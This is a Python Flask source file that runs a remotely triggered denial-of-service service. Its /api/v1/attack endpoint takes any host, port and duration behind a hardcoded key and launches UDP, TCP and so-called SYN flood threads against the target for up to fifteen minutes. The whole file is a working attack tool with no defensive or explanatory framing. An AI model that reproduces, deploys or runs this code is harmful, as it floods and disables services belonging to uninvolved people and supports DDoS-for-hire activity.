from flask import Flask, request
import threading
import socket
import random
import time
import os
import concurrent.futures

app = Flask(__name__)

API_KEY = "z_psr6hn0inxLW5xSin59tVfAJq36XabJpuerWMSAZc"  # Change this strong key

def udp_flood(target, port, duration):
    end = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random._urandom(4096)  # Heavy packet
    while time.time() < end:
        try:
            sock.sendto(payload, (target, port))
        except:
            pass

def tcp_flood(target, port, duration):
    end = time.time() + duration
    while time.time() < end:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target, port))
            s.sendall(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n" * 10)
            s.close()
        except:
            pass

def syn_flood(target, port, duration):
    end = time.time() + duration
    while time.time() < end:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((target, port))
            s.close()
        except:
            pass

@app.route('/api/v1/attack')
def attack():
    key = request.args.get('key')
    host = request.args.get('host')
    port = request.args.get('port')
    duration = request.args.get('time')

    if key != API_KEY:
        return "INVALID KEY", 403

    try:
        port = int(port)
        duration = int(duration)
        if duration > 900:   # Max 15 minutes
            duration = 900
    except:
        return "INVALID PARAMS", 400

    print(f"[+] ATTACK STARTED → {host}:{port} | Time: {duration}s | Methods: UDP+TCP+SYN")

    # Multiple threads for real power
    threads = []
    for _ in range(8):   # 8 UDP threads
        t = threading.Thread(target=udp_flood, args=(host, port, duration))
        t.daemon = True
        t.start()
        threads.append(t)

    for _ in range(4):   # 4 TCP threads
        t = threading.Thread(target=tcp_flood, args=(host, port, duration))
        t.daemon = True
        t.start()
        threads.append(t)

    for _ in range(3):   # SYN flood
        t = threading.Thread(target=syn_flood, args=(host, port, duration))
        t.daemon = True
        t.start()

    return "SUCCESS", 200

@app.route('/status')
def status():
    return "🚀 API FULL POWER ON | ALL PORTS | UDP+TCP+SYN ACTIVE"

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)